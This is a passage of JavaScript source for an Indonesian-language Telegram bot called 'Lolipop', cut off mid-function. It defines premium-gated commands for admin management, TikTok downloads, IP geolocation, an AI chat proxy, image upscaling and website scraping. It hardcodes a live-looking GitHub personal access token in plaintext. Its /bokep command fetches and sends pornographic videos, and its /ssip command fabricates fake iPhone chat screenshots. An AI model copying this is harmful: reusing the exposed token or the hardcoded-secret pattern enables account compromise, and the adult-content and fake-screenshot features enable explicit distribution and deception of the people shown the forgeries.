Lolipop.onText(/\/addadmin(?:\s+(\d+))?/i, (msg, match) => {
  const fromId = msg.from.id;
  const chatId = msg.chat.id;

  if (!isOwner(fromId)) {
    return Lolipop.sendMessage(chatId, "❌ Anda Terdeteksi Bukan Owner!", { reply_to_message_id: msg.message_id });
  }

  if (!match || !match[1]) {
    return Lolipop.sendMessage(
      chatId,
      "🪧 Format salah! /addadmin ID",
      { 
        parse_mode: "HTML",
        reply_to_message_id: msg.message_id 
      }
    );
  }

  const userIdToAdd = match[1];
  const db = loadDB();

  if (!db.admins) db.admins = [];

  if (db.admins.includes(userIdToAdd)) {
    return Lolipop.sendMessage(
      chatId, 
      "❌ User ini Sudah menjadi admin.", 
      { reply_to_message_id: msg.message_id }
    );
  }

  db.admins.push(userIdToAdd);
  saveDB(db);

  Lolipop.sendMessage(
    chatId, 
    `⸙ User ${userIdToAdd} sekarang menjadi admin.`, 
    { reply_to_message_id: msg.message_id }
  );
});

Lolipop.onText(/\/deladmin(?:\s+(\d+))?/i, (msg, match) => {
  const fromId = msg.from.id;
  const chatId = msg.chat.id;

  if (!isOwner(fromId)) {
    return Lolipop.sendMessage(
      chatId, 
      "❌ Anda Terdeteksi Bukan Owner!", 
      { reply_to_message_id: msg.message_id }
    );
  }

  if (!match || !match[1]) {
    return Lolipop.sendMessage(
      chatId,
      "🪧 Format salah! /deladmin ID",
      { 
        parse_mode: "HTML",
        reply_to_message_id: msg.message_id 
      }
    );
  }

  const userIdToDel = match[1];
  const db = loadDB();

  if (!db.admins) db.admins = [];

  if (!db.admins.includes(userIdToDel)) {
    return Lolipop.sendMessage(
      chatId, 
      `❌ User ${userIdToDel} tidak ditemukan dalam daftar admin.`, 
      { reply_to_message_id: msg.message_id }
    );
  }

  db.admins = db.admins.filter(id => id !== userIdToDel);
  saveDB(db);

  Lolipop.sendMessage(
    chatId, 
    `⸙ User ${userIdToDel} bukan admin lagi.`, 
    { reply_to_message_id: msg.message_id }
  );
});

Lolipop.onText(/\/setcd(?:\s+(.+))?/, (msg, match) => {
  const fromId = msg.from.id;
  const chatId = msg.chat.id;

  if (!isOwner(fromId) && !isAdmin(fromId)) {
    return Lolipop.sendMessage(
      chatId, 
      "❌ Anda Terdeteksi Bukan Owner / Admin!", 
      { reply_to_message_id: msg.message_id }
    );
  }

  if (!match || !match[1]) {
    return Lolipop.sendMessage(
      chatId,
      "🪧 Format salah! /setcd 5m ─ (s)econds",
      { 
        parse_mode: "HTML",
        reply_to_message_id: msg.message_id 
      }
    );
  }

  const result = setCooldown(match[1]);
  Lolipop.sendMessage(
    chatId, 
    result, 
    { reply_to_message_id: msg.message_id }
  );
});

Lolipop.onText(/^\/bokep(?:@[\w_]+)? (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const fromId = msg.from.id;
  const text = match[1];
  const userId = msg.from.id;
  
  if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }

  try {
    const loadingMsg = await Lolipop.sendMessage(
      chatId,
      `⏳ Mencari video...\n🔍 Kata kunci: ${text}`,
      { reply_to_message_id: msg.message_id, parse_mode: "Markdown" }
    );

    const editMessage = async (newText) => {
      try {
        await Lolipop.editMessageText(newText, {
          chat_id: chatId,
          message_id: loadingMsg.message_id,
          parse_mode: "Markdown",
        });
      } catch (err) {
        console.log("⚠️ Gagal edit pesan:", err.message);
      }
    };

    await editMessage(`🔍 *Mencari video...*\nKata kunci : ${text}`);
    const res = await fetch(
      `https://restapi-v2.simplebot.my.id/search/xnxx?q=${encodeURIComponent(text)}`
    );

    if (!res.ok) throw new Error(`Gagal ambil data pencarian (${res.status})`);
    const data = await res.json().catch(() => ({}));

    if (!data.status || !Array.isArray(data.result) || !data.result.length) {
      return editMessage(`⚠️ Tidak ada hasil ditemukan untuk: ${text}`);
    }

    const top = data.result[0];
    const title = top.title || text;
    const link = top.link;

    await editMessage(`⌛ Mengambil detail video...\n⎙ Judul : ${title}`);

    const dlRes = await fetch(
      `https://restapi-v2.simplebot.my.id/download/xnxx?url=${encodeURIComponent(link)}`
    );
    if (!dlRes.ok) throw new Error(`Gagal ambil detail (${dlRes.status})`);
    const dlData = await dlRes.json().catch(() => ({}));

    const high = dlData?.result?.files?.high;
    if (!high) {
      return editMessage(`⚠️ Video tidak memiliki kualitas High (HD)\n⎙ Judul : ${title}`);
    }

    await editMessage(`⌭ Mengunduh video...\n⎋ Resolusi : High`);

    const videoRes = await fetch(high);
    if (!videoRes.ok) throw new Error(`Gagal unduh file video (${videoRes.status})`);
    const buffer = Buffer.from(await videoRes.arrayBuffer());

    const filePath = path.join(process.cwd(), `temp_${Date.now()}.mp4`);
    fs.writeFileSync(filePath, buffer);

    await editMessage(`✅ Video ditemukan!\n📤 Mengirim ke chat...`);
    await Lolipop.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});

    await Lolipop.sendVideo(chatId, filePath, {
      caption: `
\`\`\`
🎬 HASIL VIDEO BOKEP
⎙ Judul : ${title}
⎋ Resolusi : High
\`\`\`
`,
      parse_mode: "Markdown",
      reply_to_message_id: msg.message_id,
      supports_streaming: true,
    });

    fs.unlinkSync(filePath);
  } catch (e) {
    console.error("❌ Error /bokep:", e);
    await Lolipop.sendMessage(
      chatId,
      `❌ Terjadi kesalahan saat mengambil data\n\n\`\`\`${e.message}\`\`\``,
      { reply_to_message_id: msg.message_id, parse_mode: "Markdown" }
    );
  }
});

Lolipop.onText(/^\/bokep(?:@[\w_]+)?$/, (msg) => {
  const chatId = msg.chat.id;
  const fromId = msg.from.id;
  const userId = msg.from.id;
  
  if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }
  
  Lolipop.sendMessage(chatId, `🪧 Gunakan: /bokep <kata kunci>`, {
    reply_to_message_id: msg.message_id,
  });
});

Lolipop.onText(/^\/ssip(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const fromId = msg.from.id;
  const input = match[1];
  const senderId = msg.from.id;
  const userId = msg.from.id;
  
  if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }
    
  if (!input) {
    return Lolipop.sendMessage(chatId,
      "🪧 Format salah.\n\nContoh:\n`/ssip Name | 21:45 | 77 | TELKOMSEL`",
      { parse_mode: "Markdown" }
    );
  }

  const parts = input.split("|").map(p => p.trim());
  const text = parts[0];
  const time = parts[1] || "00:00";
  const battery = parts[2] || "100";
  const carrier = parts[3] || "TELKOMSEL";

  const apiUrl = `https://brat.siputzx.my.id/iphone-quoted?time=${encodeURIComponent(time)}&messageText=${encodeURIComponent(text)}&carrierName=${encodeURIComponent(carrier)}&batteryPercentage=${encodeURIComponent(battery)}&signalStrength=4&emojiStyle=apple`;

  try {
    await Lolipop.sendChatAction(chatId, "upload_photo");

    const response = await axios.get(apiUrl, { responseType: "arraybuffer" });
    const buffer = Buffer.from(response.data, "binary");

    await Lolipop.sendPhoto(chatId, buffer, {
      caption: `\`\`\`
「 ⚆ 」IPhone Generate\`\`\`
Chat : \`${text}\`
Time : ${time}
Baterry : ${battery}%
Kartu : ${carrier}
`,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [
          [{ text: "「 αµƭɦσɾ 」", url: "https://t.me/Popyeyeye" }],
          [{ text: "「 σωɳεɾ 」", url: "https://t.me/zayOwL7" }]
        ]
      }
    });
  } catch (err) {
    console.error(err.message);
    Lolipop.sendMessage(chatId, "❌ Terjadi kesalahan saat memproses gambar.");
  }
});

const MEK_TOKEN = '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';
const GITHUB_STORAGE = 'dirgaxnx/Upload';
const BRANCH = 'main';

Lolipop.onText(/\/uploadgithub/, async (msg) => {
    const chatId = msg.chat.id;
    const fromId = msg.from.id;
    const userId = msg.from.id;
    
    if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }
    
    if (!msg.reply_to_message) {
        return Lolipop.sendMessage(chatId, '🪧 Reply ke gambar/video dengan /uploadgithub');
    }

    const repliedMsg = msg.reply_to_message;
    
    if (!repliedMsg.photo && !repliedMsg.video) {
        return Lolipop.sendMessage(chatId, 'Reply ke gambar atau video');
    }

    try {
        await Lolipop.sendMessage(chatId, 'Uploading...');

        let fileId, mimeType;

        if (repliedMsg.photo) {
            fileId = repliedMsg.photo[repliedMsg.photo.length - 1].file_id;
            
            mimeType = 'image/jpeg'; 
        } else {
            fileId = repliedMsg.video.file_id;
            mimeType = 'video/mp4'; 
        }
        
        const fileExtension = mimeType.includes('image') ? 'jpg' : 'mp4';
        const fileName = `${mimeType.includes('image') ? 'photo' : 'video'}_${Date.now()}.${fileExtension}`;


        const fileInfo = await Lolipop.getFile(fileId);
        const fileUrl = `https://api.telegram.org/file/bot${BOT_TOKEN}/${fileInfo.file_path}`; 
        
        const response = await axios.get(fileUrl, { 
            responseType: 'arraybuffer' 
        });
        
        const fileBuffer = Buffer.from(response.data);

        const contentBase64 = fileBuffer.toString('base64');
        
        const githubResponse = await axios.put(
            `https://api.github.com/repos/${GITHUB_STORAGE}/contents/${fileName}`,
            {
                message: `Upload ${fileName} via Telegram Bot`,
                content: contentBase64,
                branch: BRANCH
            },
            {
                headers: {
                    'Authorization': `token ${MEK_TOKEN}`,
                    'Content-Type': 'application/json',
                    'Accept': 'application/vnd.github.v3+json'
                }
            }
        );

        const downloadUrl = githubResponse.data.content.download_url;
        await Lolipop.sendMessage(chatId, `🚀 Berhasil diunggah!\n\nURL: ${downloadUrl}`, {
            reply_to_message_id: repliedMsg.message_id
        });

    } catch (error) {
        console.error('GITHUB UPLOAD ERROR:', error.response?.data || error.message);
        
        let errorMsg = 'Upload gagal. ';
        
        if (error.response?.status === 401) {
            errorMsg += 'Token GitHub salah atau tidak memiliki izin tulis (401 Unauthorized).';
        } else if (error.response?.status === 404) {
            errorMsg += 'Repositori tidak ditemukan (404 Not Found) atau nama branch salah.';
        } else if (error.response?.status === 422) {
             errorMsg += 'Kesalahan pemrosesan (422 Unprocessable Entity). Mungkin file terlalu besar atau format Base64 salah.';
        } else {
            errorMsg += 'Terjadi kesalahan tidak terduga. Cek konsol server.';
        }
        
        await Lolipop.sendMessage(chatId, errorMsg);
    }
});

Lolipop.onText(/^\/tiktoksearch (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const fromId = msg.from.id;
  const userId = msg.from.id;
  const keyword = match[1].trim();
  
  if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }

  if (!keyword) {
    return Lolipop.sendMessage(
      chatId,
      "🪧 Masukkan kata kunci!\nContoh: `/tiktoksearch zoro edit`",
      { parse_mode: "Markdown" }
    );
  }

  const loading = await Lolipop.sendMessage(chatId, "⸙ SEARCHING VIDEO TIKTOK......");

  try {
    const searchUrl = `https://www.tikwm.com/api/feed/search?keywords=${encodeURIComponent(keyword)}&count=5`;
    const res = await axios.get(searchUrl, { timeout: 20000 });
    const data = res.data;

    const videos =
      data.data?.videos ||
      data.data?.list ||
      data.data?.aweme_list ||
      data.data ||
      [];

    if (!Array.isArray(videos) || videos.length === 0) {
      await Lolipop.deleteMessage(chatId, loading.message_id).catch(() => {});
      return Lolipop.sendMessage(chatId, "⚠️ Tidak ada hasil ditemukan untuk kata kunci tersebut.");
    }

    const topVideos = videos.slice(0, 5);

    const uniqueKey = Math.random().toString(36).substring(2, 10);
    tiktokCache.set(uniqueKey, topVideos);

    const keyboard = topVideos.map((v, i) => {
      const title = (v.title || "Tanpa Judul").slice(0, 35);
      return [
        { text: `${i + 1}. ${title}`, callback_data: `tiktok|${uniqueKey}|${i}` },
      ];
    });

    await Lolipop.deleteMessage(chatId, loading.message_id).catch(() => {});
    await Lolipop.sendMessage(
      chatId,
      `⸙ Ditemukan *${topVideos.length}* hasil untuk:\n\`${keyword}\`\nPilih salah satu video di bawah ini:`,
      {
        parse_mode: "Markdown",
        reply_markup: { inline_keyboard: keyboard },
      }
    );
  } catch (err) {
    console.error("❌ TikTok Search Error:", err.message);
    await Lolipop.deleteMessage(chatId, loading.message_id).catch(() => {});
    Lolipop.sendMessage(chatId, "⚠️ Gagal mengambil hasil pencarian TikTok.");
  }
});
Lolipop.on("callback_query", async (query) => {
  const chatId = query.message.chat.id;
  const data = query.data;

  if (!data.startsWith("tiktok|")) return;

  await Lolipop.answerCallbackQuery(query.id, { text: "⏳ MENGUNDUH VIDEO SABAR LOADING....." });

  const [, cacheKey, indexStr] = data.split("|");
  const index = parseInt(indexStr, 10);

  const cached = tiktokCache.get(cacheKey);
  if (!cached || !cached[index]) {
    return Lolipop.sendMessage(chatId, "⚠️ Data video tidak ditemukan (cache kedaluwarsa).");
  }

  const v = cached[index];
  const author =
    v.author?.unique_id || v.author?.nickname || v.user?.unique_id || "unknown";
  const videoId = v.video_id || v.id || v.aweme_id || v.short_id || v.video?.id;
  const tiktokUrl = `https://www.tiktok.com/@${author}/video/${videoId}`;

  try {
    const res = await axios.post(
      "https://www.tikwm.com/api/",
      `url=${encodeURIComponent(tiktokUrl)}`,
      {
        headers: { "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8" },
        timeout: 30000,
      }
    );

    const result = res.data;
    if (!result || result.code !== 0 || !result.data) {
      throw new Error("Video tidak valid.");
    }

    const vid = result.data;
    const videoUrl = vid.play || vid.hdplay || vid.wmplay || vid.play_addr;

    const caption = `\`\`\`
☀ Lolipop Searching\`\`\`
Video : *${vid.title || "Video TikTok"}*
Author : @${vid.author?.unique_id || "unknown"}
Likes : ${vid.digg_count || 0} 
Comment : ${vid.comment_count || 0}
[🌐 Lihat di TikTok](${tiktokUrl})`;

    await Lolipop.sendVideo(chatId, videoUrl, {
      caption,
      parse_mode: "Markdown",
    });

  } catch (err) {
    console.error("❌ Gagal download:", err.message);
    Lolipop.sendMessage(chatId, "⚠️ Gagal mengunduh video TikTok.");
  }
});

Lolipop.onText(/^\/tiktokdl(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const fromId = msg.from.id;
  const userId = msg.from.id;
  const args = match[1]?.trim();
  
  if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }
    
  if (!args)
    return Lolipop.sendMessage(
      chatId,
      "🪧 Format: /tiktokdl https://example.com/"
    );

  let url = args;

  if (msg.entities) {
    for (const e of msg.entities) {
      if (e.type === "url") {
        url = msg.text.substring(e.offset, e.offset + e.length);
        break;
      }
    }
  }

  const wait = await Lolipop.sendMessage(chatId, "Memproses Pastikan Jaringan Anda Bagus...");

  try {
    const { data } = await axios.get("https://tikwm.com/api/", {
      params: { url },
      headers: {
        "user-agent":
          "Mozilla/5.0 (Linux; Android 11; Mobile) AppleWebKit/537.36 Chrome/123 Safari/537.36",
        "accept": "application/json,text/plain,*/*",
        "referer": "https://tikwm.com/"
      },
      timeout: 20000
    });

    if (!data || data.code !== 0 || !data.data)
      return Lolipop.sendMessage(chatId, "❌ ☇ Gagal ambil data video, pastikan link valid");

    const d = data.data;

    if (Array.isArray(d.images) && d.images.length) {
      const imgs = d.images.slice(0, 10);
      const media = [];

      for (const img of imgs) {
        const res = await axios.get(img, { responseType: "arraybuffer" });
        media.push({
          type: "photo",
          media: { source: Buffer.from(res.data) }
        });
      }

      await Lolipop.sendMediaGroup(chatId, media);
      return;
    }

    const videoUrl = d.play || d.hdplay || d.wmplay;
    if (!videoUrl)
      return Lolipop.sendMessage(chatId, "❌ ☇ Tidak ada link video yang bisa diunduh");

    const video = await axios.get(videoUrl, {
      responseType: "arraybuffer",
      headers: {
        "user-agent":
          "Mozilla/5.0 (Linux; Android 11; Mobile) AppleWebKit/537.36 Chrome/123 Safari/537.36"
      },
      timeout: 30000
    });

    await Lolipop.sendVideo(
      chatId,
      Buffer.from(video.data),
      { supports_streaming: true },
      { filename: `${d.id || Date.now()}.mp4` }
    );
  } catch (e) {
    const errMsg = e?.response?.status
      ? `❌ ☇ Error ${e.response.status} saat mengunduh video`
      : "❌ ☇ Gagal mengunduh, koneksi lambat atau link salah";
    await Lolipop.sendMessage(chatId, errMsg);
  } finally {
    try {
      await Lolipop.deleteMessage(chatId, wait.message_id);
    } catch {}
  }
});

Lolipop.onText(/^\/ipinfo(?:\s+(.+))?$/, async (msg, match) => {
  const chatId = msg.chat.id;
  const fromId = msg.from.id;
  const userId = msg.from.id;
  const ip = match && match[1] ? match[1].trim() : null;
  
  if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }
  
  if (!ip) {
    return Lolipop.sendMessage(chatId, "🪧 Format: /ipinfo 8.8.8.8");
  }

  function isValidIPv4(ip) {
    const parts = ip.split(".");
    if (parts.length !== 4) return false;
    return parts.every(p => {
      if (!/^\d{1,3}$/.test(p)) return false;
      if (p.length > 1 && p.startsWith("0")) return false;
      const n = Number(p);
      return n >= 0 && n <= 255;
    });
  }

  function isValidIPv6(ip) {
    const ipv6Regex = /^(([0-9a-fA-F]{1,4}:){7}[0-9a-fA-F]{1,4}|(::)|(::[0-9a-fA-F]{1,4})|([0-9a-fA-F]{1,4}::[0-9a-fA-F]{0,4})|([0-9a-fA-F]{1,4}(:[0-9a-fA-F]{1,4}){0,6}::([0-9a-fA-F]{1,4}){0,6}))$/;
    return ipv6Regex.test(ip);
  }

  if (!isValidIPv4(ip) && !isValidIPv6(ip)) {
    return Lolipop.sendMessage(chatId, "❌ ☇ IP tidak valid. Masukkan IPv4 (contoh: 8.8.8.8) atau IPv6 yang benar.");
  }

  let processingMsg = await Lolipop.sendMessage(chatId, `🔎 ☇ Tracking IP ${ip} — sedang memproses...`);

  try {
    const steps = [
      { p: 10, text: "MENYIAPKAN KONEKSI SERVER..." },
      { p: 30, text: "MENGAMBIL DATA IP..." },
      { p: 50, text: "MENGANALISIS LOKASI IP..." },
      { p: 75, text: "MENYUSUN HASIL AKHIR..." },
      { p: 100, text: "SELESAI BY LOLIPOP" },
    ];

    for (const step of steps) {
      await new Promise(r => setTimeout(r, 400 + Math.random() * 300));
      await Lolipop.editMessageText(
        `🔎 ☇ Tracking IP ${ip}\n${step.p}% ${step.text}`,
        { chat_id: chatId, message_id: processingMsg.message_id }
      ).catch(() => {});
    }

    const res = await axios.get(`https://ipwhois.app/json/${encodeURIComponent(ip)}`, { timeout: 10000 });
    const data = res.data;

    if (!data || data.success === false) {
      return Lolipop.editMessageText(`❌ ☇ Gagal mendapatkan data untuk IP: ${ip}`, {
        chat_id: chatId,
        message_id: processingMsg.message_id,
      });
    }

    const lat = data.latitude || "";
    const lon = data.longitude || "";
    const mapsUrl = lat && lon ? `https://www.google.com/maps/search/?api=1&query=${encodeURIComponent(lat + "," + lon)}` : null;

    const caption = `\`\`\`
⬡═―—⊱ ⎧ FlowX Infinite ⎭ ⊰―—═⬡\`\`\`
⌑ IP: ${data.ip || "-"}
⌑ Country: ${data.country || "-"} ${data.country_code ? `(${data.country_code})` : ""}
⌑ Region: ${data.region || "-"}
⌑ City: ${data.city || "-"}
⌑ ZIP: ${data.postal || "-"}
⌑ Timezone: ${data.timezone_gmt || "-"}
⌑ ISP: ${data.isp || "-"}
⌑ Org: ${data.org || "-"}
⌑ ASN: ${data.asn || "-"}
⌑ Lat/Lon: ${lat || "-"}, ${lon || "-"}
`.trim();

    const options = {
      parse_mode: "Markdown",
      reply_markup: mapsUrl
        ? {
            inline_keyboard: [
              [{ text: "⌜ Lokasi ⌟ ☇ 𝖧𝖾𝗋𝖾", url: mapsUrl }]
            ]
          }
        : undefined,
    };

    await Lolipop.editMessageText(caption, {
      chat_id: chatId,
      message_id: processingMsg.message_id,
      ...options,
    }).catch(async () => {
      await Lolipop.sendMessage(chatId, caption, options);
    });

  } catch (err) {
    console.error("TrackIP Error:", err);
    await Lolipop.editMessageText(
      "❌ ☇ Terjadi kesalahan saat mengambil data IP (timeout atau API tidak merespon). Coba lagi nanti.",
      { chat_id: chatId, message_id: processingMsg.message_id }
    ).catch(async () => {
      await Lolipop.sendMessage(chatId, "❌ ☇ Terjadi kesalahan saat mengambil data IP.");
    });
  }
});

const aiUsers = new Set();

Lolipop.onText(/^\/chatai(?:@[\w_]+)?(?: (.*))?/, async (msg, match) => {
    const chatId = msg.chat.id;
    const fromId = msg.from.id;
    const userId = msg.from.id;
    
    if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }
  
    aiUsers.add(userId);

    let prompt = match[1]?.trim();
    const reply = msg.reply_to_message;

    if (!prompt && reply && reply.from.id === Lolipop.botInfo.id) {
        prompt = reply.text;
    }

    if (reply) {
        if (reply.text) {
            prompt = `Perbaiki atau lanjutkan teks berikut:\n\n${reply.text}`;
        }

        if (reply.document) {
            const file = await Lolipop.getFile(reply.document.file_id);
            const fileUrl = `https://api.telegram.org/file/bot${TOKEN}/${file.file_path}`;
            prompt = `Perbaiki FILE berikut:\n${fileUrl}`;
        }

        if (reply.photo) {
            const photo = reply.photo[reply.photo.length - 1];
            const file = await Lolipop.getFile(photo.file_id);
            const fileUrl = `https://api.telegram.org/file/bot${TOKEN}/${file.file_path}`;
            prompt = `Perbaiki kualitas foto berikut dan kirimkan hasilnya:\n${fileUrl}`;
        }
    }

    if (!prompt) {
        return Lolipop.sendMessage(chatId, "🪧 Format salah.\nGunakan `/chatai <teks>` atau reply teks/foto.", {
            parse_mode: "Markdown"
        });
    }

    const waitMsg = await Lolipop.sendMessage(chatId, "⏳ AI sedang memproses...");

    try {
        const apiURL = `https://api.ootaizumi.web.id/ai/copilot?prompt=${encodeURIComponent(prompt)}`;
        const res = await fetch(apiURL);
        const data = await res.json();

        const aiText = data.result?.text || data.result || "";

        const fileRegex = /FILE:\s*(https?:\/\/\S+)/i;
        const fileMatch = aiText.match(fileRegex);

        if (fileMatch) {
            await Lolipop.editMessageText("⸙ Mengirim file hasil AI...", {
                chat_id: chatId,
                message_id: waitMsg.message_id
            });

            return Lolipop.sendDocument(chatId, fileMatch[1]);
        }

        const imgRegex = /IMAGE:\s*(https?:\/\/\S+)/i;
        const imgMatch = aiText.match(imgRegex);

        if (imgMatch) {
            await Lolipop.editMessageText("⸙ Mengirim gambar hasil AI...", {
                chat_id: chatId,
                message_id: waitMsg.message_id
            });

            return Lolipop.sendPhoto(chatId, imgMatch[1]);
        }

        await Lolipop.editMessageText(aiText, {
            chat_id: chatId,
            message_id: waitMsg.message_id
        });

    } catch (err) {
        console.error(err);
        await Lolipop.editMessageText("❌ Terjadi kesalahan. Silakan coba lagi.", {
            chat_id: chatId,
            message_id: waitMsg.message_id
        });
    }
});

Lolipop.onText(/^\/HD$/, async (msg) => {
  const chatId = msg.chat.id;
  const fromId = msg.from.id;
  const messageId = msg.message_id;
  
  if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }

  if (!msg.reply_to_message || !msg.reply_to_message.photo) {
    return Lolipop.sendMessage(chatId, "🪧 Balas gambar dengan perintah /HD", {
      reply_to_message_id: messageId
    });
  }

  const photo = msg.reply_to_message.photo.slice(-1)[0];
  const file = await Lolipop.getFile(photo.file_id);
  const fileUrl = `https://api.telegram.org/file/bot${TOKEN}/${file.file_path}`;
  const tempFile = `./temp_${Date.now()}.jpg`;

  try {
    const processingMsg = await Lolipop.sendMessage(chatId, "⸙ Memproses gambar... Meningkatkan kualitas ke HD!", {
      reply_to_message_id: messageId
    });

    const res = await axios.get(fileUrl, { responseType: "arraybuffer" });
    fs.writeFileSync(tempFile, res.data);

    let metode = "";
    let hasil = null;

    try { hasil = await Pxpic(tempFile, "enhance"); if (hasil?.resultImageUrl) metode = "Pxpic Enhance"; } catch (e) { console.log("Pxpic Enhance gagal:", e.message); }
    if (!hasil?.resultImageUrl) { try { hasil = await Pxpic(tempFile, "upscale"); if (hasil?.resultImageUrl) metode = "Pxpic Upscale"; } catch (e) { console.log("Pxpic Upscale gagal:", e.message); } }
    if (!hasil?.resultImageUrl) { try { hasil = await Pxpic(tempFile, "restore"); if (hasil?.resultImageUrl) metode = "Pxpic Restore"; } catch (e) { console.log("Pxpic Restore gagal:", e.message); } }

    if (!hasil?.resultImageUrl && !hasil) { try { hasil = await remini(tempFile); if (hasil) metode = "Remini AI"; } catch (e) { console.log("Remini gagal:", e.message); } }

    if (hasil?.resultImageUrl) {
      await Lolipop.sendPhoto(chatId, hasil.resultImageUrl, {
        caption: `⎙ Gambar berhasil di-HD kan!\n☇ Metode: ${metode}\nLolipop No Mercy`,
        reply_to_message_id: messageId
      });
    } else if (hasil) {
      await Lolipop.sendPhoto(chatId, Buffer.from(hasil), {
        caption: `⎙ Gambar berhasil di-HD kan!\n☇ Metode: ${metode}\nLolipop No Mercy`,
        reply_to_message_id: messageId
      });
    } else {
      await Lolipop.sendMessage(chatId, "❌ Semua metode enhancement gagal:\n- Pxpic Enhance\n- Pxpic Upscale\n- Pxpic Restore\n- Remini AI", {
        reply_to_message_id: messageId
      });
    }

    await Lolipop.deleteMessage(chatId, processingMsg.message_id);
    fs.unlinkSync(tempFile);

  } catch (err) {
    if (fs.existsSync(tempFile)) fs.unlinkSync(tempFile);
    await Lolipop.sendMessage(chatId, "⚠️ Terjadi kesalahan: " + err.message, {
      reply_to_message_id: messageId
    });
  }
});

Lolipop.onText(/^\/getcode(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const fromId = msg.from.id;
  const userId = msg.from.id;
  const url = match[1] ? match[1].trim() : null;
  
  if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }

  if (!url) {
    return Lolipop.sendMessage(
      chatId,
      "🪧 Example: /getcode https://example.com"
    );
  }

  if (!/^https?:\/\/.+/i.test(url)) {
    return Lolipop.sendMessage(chatId, "🪧 Format URL tidak valid.\nContoh: /getcode https://example.com");
  }

  const loading = await Lolipop.sendMessage(chatId, "☄ Mengecek dan mengambil file...");

  try {
    const headRes = await fetch(url, { method: "HEAD" });
    const contentType = headRes.headers.get("content-type") || "";
    const extMatch = url.match(/\.(\w+)$/i);
    const ext = extMatch ? extMatch[1].toLowerCase() : "";

    const isHTML = contentType.includes("text/html") || ext === "html" || ext === "";

    if (isHTML) {
      const res = await fetch(url);
      const html = await res.text();
      const tmpDir = path.join("./tmp", `site-${Date.now()}`);
      fs.mkdirSync(tmpDir, { recursive: true });

      fs.writeFileSync(path.join(tmpDir, "index.html"), html);

      const $ = cheerio.load(html);
      const resources = new Set();

      $("link[href], script[src], img[src]").each((_, el) => {
        const attr = $(el).attr("href") || $(el).attr("src");
        if (attr && !attr.startsWith("data:")) {
          const fullUrl = new URL(attr, url).href;
          resources.add(fullUrl);
        }
      });

      for (const resUrl of resources) {
        try {
          const fileRes = await fetch(resUrl);
          if (!fileRes.ok) continue;
          const buffer = await fileRes.arrayBuffer();
          const filePath = path.join(tmpDir, path.basename(resUrl.split("?")[0]));
          fs.writeFileSync(filePath, Buffer.from(buffer));
        } catch {
          continue;
        }
      }

      const zip = new AdmZip();
      zip.addLocalFolder(tmpDir);
      const zipPath = path.join("./tmp", `source-${Date.now()}.zip`);
      zip.writeZip(zipPath);

      await Lolipop.sendDocument(chatId, zipPath, {}, { filename: "source.zip" });

      fs.rmSync(tmpDir, { recursive: true, force: true });
      fs.unlinkSync(zipPath);

      await Lolipop.editMessageText("☄ Website dikumpulkan & dikirim sebagai ZIP.", {
        chat_id: chatId,
        message_id: loading.message_id,
      });

    } else {
      const res = await fetch(url);
      if (!res.ok) throw new Error(`Gagal mengambil file status ${res.status}`);

      const buffer = await res.arrayBuffer();
      const extFile = ext || "txt";
      const fileName = `code-${Date.now()}.${extFile}`;
      const filePath = path.join("./tmp", fileName);
      fs.mkdirSync("./tmp", { recursive: true });
      fs.writeFileSync(filePath, Buffer.from(buffer));

      await Lolipop.sendDocument(chatId, filePath, {}, { filename: fileName });
      fs.unlinkSync(filePath);

      await Lolipop.editMessageText("☇ File tunggal berhasil diunduh dan dikirim.", {
        chat_id: chatId,
        message_id: loading.message_id,
      });
    }

  } catch (err) {
    console.error("❌ Gagal ambil kode:", err);
    await Lolipop.editMessageText(`❌ Gagal mengambil: ${err.message}`, {
      chat_id: chatId,
      message_id: loading.message_id,
    });
  }
});

Lolipop.onText(/\/anime(?:\s+(.+))?/, async (msg, match) => {
    const chatId = msg.chat.id;
    const fromId = msg.from.id;
    const userId = msg.from.id;
    const query = match[1]?.trim();
    
    if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }

    if (!query) {
      return Lolipop.sendMessage(chatId, "🪧 Format Salah : `/anime <judul anime>`", { parse_mode: "Markdown" });
    }

    try {
      const url = `https://api.jikan.moe/v4/anime?q=${encodeURIComponent(query)}&limit=1`;
      const res = await fetch(url);
      const data = await res.json();

      if (!data?.data || data.data.length === 0) {
        return Lolipop.sendMessage(chatId, "❌ Tidak Menemukan Daftar Anime dengan judul tersebut.");
      }

      const anime = data.data[0];
